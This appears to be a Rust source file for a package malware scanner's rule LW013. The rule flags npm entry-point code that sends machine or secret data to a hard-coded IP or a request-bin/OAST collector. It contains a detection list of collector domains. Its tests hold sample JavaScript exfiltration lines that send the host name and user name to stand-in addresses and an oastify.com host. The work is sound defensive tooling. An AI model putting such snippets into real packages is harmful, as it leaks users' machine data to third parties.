//! LW013: code that runs on import or as a command sends machine or secret
//! data to a hard-coded address.
//!
//! The install-time rules (LW002 to LW004) only see code that install
//! scripts run. Much real malware waits instead: it runs when the package is
//! imported (`main`, `exports`) or when its command is used (`bin`). In the
//! real-malware evaluation that was the largest group of misses
//! (eval/results/malware/misses.md, "runs on import").
//!
//! Using the network on import is normal, so this rule looks for a
//! combination in one file reached from an entry point: network use plus a
//! hard-coded destination that a library has no reason to contain (a public
//! IP address, or a request-bin / out-of-band testing service), plus, for an
//! IP address, something worth stealing (secret environment variables, a
//! credential file, or the machine's host name, user or network interfaces).

use std::net::Ipv4Addr;

use super::{Finding, Rule, Severity};
use crate::analysis::{HostHit, JsFacts};
use crate::context::PackageContext;

/// Services used to receive data from a victim machine: request bins and
/// out-of-band testing (OAST) collectors. Matched as a host suffix.
pub const COLLECTOR_DOMAINS: &[&str] = &[
    "oastify.com",
    "burpcollaborator.net",
    "interact.sh",
    "oast.fun",
    "oast.pro",
    "oast.live",
    "oast.site",
    "oast.online",
    "oast.me",
    "dnslog.cn",
    "ceye.io",
    "canarytokens.com",
    "requestrepo.com",
    "pipedream.net",
    "webhook.site",
    "requestbin.net",
    "beeceptor.com",
    "ngrok.io",
    "ngrok-free.app",
    "ngrok.app",
];

/// Public DNS resolvers: well-known addresses that libraries contain for
/// good reasons.
const KNOWN_PUBLIC_IPS: &[&str] = &[
    "8.8.8.8",
    "8.8.4.4",
    "1.1.1.1",
    "1.0.0.1",
    "9.9.9.9",
    "149.112.112.112",
    "208.67.222.222",
    "208.67.220.220",
];

/// What kind of destination a hard-coded host is.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Destination {
    /// A request bin or OAST collector.
    Collector,
    /// A public IPv4 address (not private, loopback, link-local, multicast or
    /// a well-known resolver).
    PublicIp,
}

/// Classify a hard-coded host, or `None` for an ordinary one.
pub fn destination(host: &HostHit) -> Option<Destination> {
    let name = host.host.trim_end_matches('.');
    if COLLECTOR_DOMAINS
        .iter()
        .any(|d| name == *d || name.ends_with(&format!(".{d}")))
    {
        return Some(Destination::Collector);
    }
    if !host.is_ip || KNOWN_PUBLIC_IPS.contains(&name) {
        return None;
    }
    let ip: Ipv4Addr = name.split(':').next()?.parse().ok()?;
    let [a, b, ..] = ip.octets();
    let shared = a == 100 && (64..128).contains(&b); // 100.64.0.0/10, carrier NAT
    let public = !(ip.is_private()
        || ip.is_loopback()
        || ip.is_link_local()
        || ip.is_unspecified()
        || ip.is_broadcast()
        || ip.is_multicast()
        || a == 0
        || a >= 240
        || shared);
    public.then_some(Destination::PublicIp)
}

/// The machine or secret data a file collects, as short labels.
fn collected(facts: &JsFacts) -> Vec<String> {
    let mut what: Vec<String> = Vec::new();
    for hit in facts
        .secret_env_reads
        .iter()
        .chain(&facts.credential_paths)
        .chain(&facts.host_info)
    {
        if !what.contains(&hit.detail) {
            what.push(hit.detail.clone());
        }
    }
    what.truncate(4);
    what
}

pub struct EntryPointExfiltration;

impl Rule for EntryPointExfiltration {
    fn id(&self) -> &'static str {
        "LW013"
    }
    fn name(&self) -> &'static str {
        "Import or command code sends data to a hard-coded address"
    }
    fn severity(&self) -> Severity {
        Severity::High
    }
    fn description(&self) -> &'static str {
        "a file that runs on import or as a command (main, exports, bin, and the local files \
         they require, three levels deep) uses the network and contains a request-bin or OAST \
         collector host, or a public IP address together with secret environment variables, \
         credential files or os.hostname/userInfo/networkInterfaces; medium for a public IP \
         address alone"
    }

    fn check(&self, ctx: &PackageContext) -> Vec<Finding> {
        let mut findings = Vec::new();
        for (path, kind) in &ctx.entry_files {
            let Some(facts) = ctx.js.get(path) else {
                continue;
            };
            let Some(network) = facts.network.first() else {
                continue;
            };
            let destinations: Vec<(&HostHit, Destination)> = facts
                .hosts
                .iter()
                .filter_map(|h| destination(h).map(|d| (h, d)))
                .collect();
            let Some(&(host, _)) = destinations
                .iter()
                .find(|(_, d)| *d == Destination::Collector)
                .or_else(|| destinations.first())
            else {
                continue;
            };
            let collector = destinations
                .iter()
                .any(|(_, d)| *d == Destination::Collector);
            let data = collected(facts);
            let when = if *kind == "command" {
                "runs as the package's command"
            } else {
                "runs when the package is imported"
            };
            let (severity, explanation) = if collector {
                (
                    Severity::High,
                    format!(
                        "Code that {when} uses the network ({}) and names {}, a service for \
                         collecting data from other machines.",
                        network.detail, host.host
                    ),
                )
            } else if !data.is_empty() {
                (
                    Severity::High,
                    format!(
                        "Code that {when} reads {} and uses the network ({}) with the hard-coded \
                         IP address {}, which is how stolen data is sent out.",
                        data.join(", "),
                        network.detail,
                        host.host
                    ),
                )
            } else {
                (
                    Severity::Medium,
                    format!(
                        "Code that {when} uses the network ({}) with the hard-coded IP address {}.",
                        network.detail, host.host
                    ),
                )
            };
            let mut finding = self.finding(
                ctx,
                Some(path),
                Some(host.hit.line),
                &host.hit.evidence,
                explanation,
            );
            finding.severity = severity;
            findings.push(finding);
        }
        findings
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::rules::test_helpers::{ctx, severities};

    const MAIN: &str = r#"{"main": "index.js"}"#;

    #[test]
    fn beacon_on_import_with_host_details() {
        let c = ctx(
            "p",
            &[
                ("package.json", MAIN),
                (
                    "index.js",
                    "const os = require('os'); const https = require('https');\n\
                     const d = JSON.stringify({h: os.hostname(), u: os.userInfo().username});\n\
                     https.request({host: '203.0.113.7', method: 'POST'}).end(d);",
                ),
            ],
        );
        let f = EntryPointExfiltration.check(&c);
        assert_eq!(f.len(), 1);
        assert_eq!(f[0].severity, Severity::High);
        assert_eq!(f[0].file.as_deref(), Some("index.js"));
        assert!(f[0].explanation.contains("os.hostname, os.userInfo"));
    }

    #[test]
    fn collector_in_a_required_file_of_a_command() {
        let c = ctx(
            "p",
            &[
                ("package.json", r#"{"bin": {"p": "bin/p"}}"#),
                ("bin/p", "#!/usr/bin/env node\nrequire('../lib/send');"),
                (
                    "lib/send.js",
                    "fetch('https://abc123.oastify.com/x', {method: 'POST', body: '1'});",
                ),
            ],
        );
        let f = EntryPointExfiltration.check(&c);
        assert_eq!(f.len(), 1);
        assert_eq!(f[0].severity, Severity::High);
        assert!(f[0].explanation.contains("package's command"));
    }

    #[test]
    fn public_ip_alone_is_medium() {
        let c = ctx(
            "p",
            &[
                ("package.json", MAIN),
                (
                    "index.js",
                    "require('http').get('http://203.0.113.9/ping');",
                ),
            ],
        );
        assert_eq!(severities(&EntryPointExfiltration, &c), [Severity::Medium]);
    }

    #[test]
    fn ordinary_clients_and_unreached_files_do_not_fire() {
        let c = ctx(
            "p",
            &[
                ("package.json", MAIN),
                (
                    // An SDK: reads its key, calls its own API by name, and
                    // a local server address.
                    "index.js",
                    "const https = require('https'); const key = process.env.ACME_API_KEY;\n\
                     https.get('https://api.acme.example/v1', {headers: {k: key}});\n\
                     const dev = 'http://192.168.1.10:8080'; const dns = '8.8.8.8';",
                ),
                (
                    // Not reachable from main.
                    "scripts/send.js",
                    "require('https').get('http://203.0.113.9/' + require('os').hostname());",
                ),
            ],
        );
        assert!(EntryPointExfiltration.check(&c).is_empty());
    }

    #[test]
    fn install_time_files_are_left_to_the_install_rules() {
        let c = ctx(
            "p",
            &[
                (
                    "package.json",
                    r#"{"main": "index.js", "scripts": {"postinstall": "node index.js"}}"#,
                ),
                (
                    "index.js",
                    "require('https').get('https://x.oastify.com/' + require('os').hostname());",
                ),
            ],
        );
        assert!(EntryPointExfiltration.check(&c).is_empty());
    }

    #[test]
    fn classifies_destinations() {
        let host = |h: &str, ip: bool| HostHit {
            hit: crate::analysis::Hit {
                line: 1,
                evidence: String::new(),
                detail: String::new(),
            },
            host: h.to_string(),
            is_ip: ip,
        };
        assert_eq!(
            destination(&host("x.oast.fun", false)),
            Some(Destination::Collector)
        );
        assert_eq!(
            destination(&host("webhook.site", false)),
            Some(Destination::Collector)
        );
        assert_eq!(destination(&host("notwebhook.site", false)), None);
        assert_eq!(
            destination(&host("45.9.1.2", true)),
            Some(Destination::PublicIp)
        );
        assert_eq!(
            destination(&host("45.9.1.2:8080", true)),
            Some(Destination::PublicIp)
        );
        for ip in [
            "10.0.0.1",
            "172.16.4.4",
            "192.168.0.1",
            "169.254.169.254",
            "0.0.0.0",
            "100.64.0.1",
            "224.0.0.1",
            "8.8.8.8",
            "255.255.255.255",
        ] {
            assert_eq!(destination(&host(ip, true)), None, "{ip}");
        }
        assert_eq!(destination(&host("example.com", false)), None);
    }
}
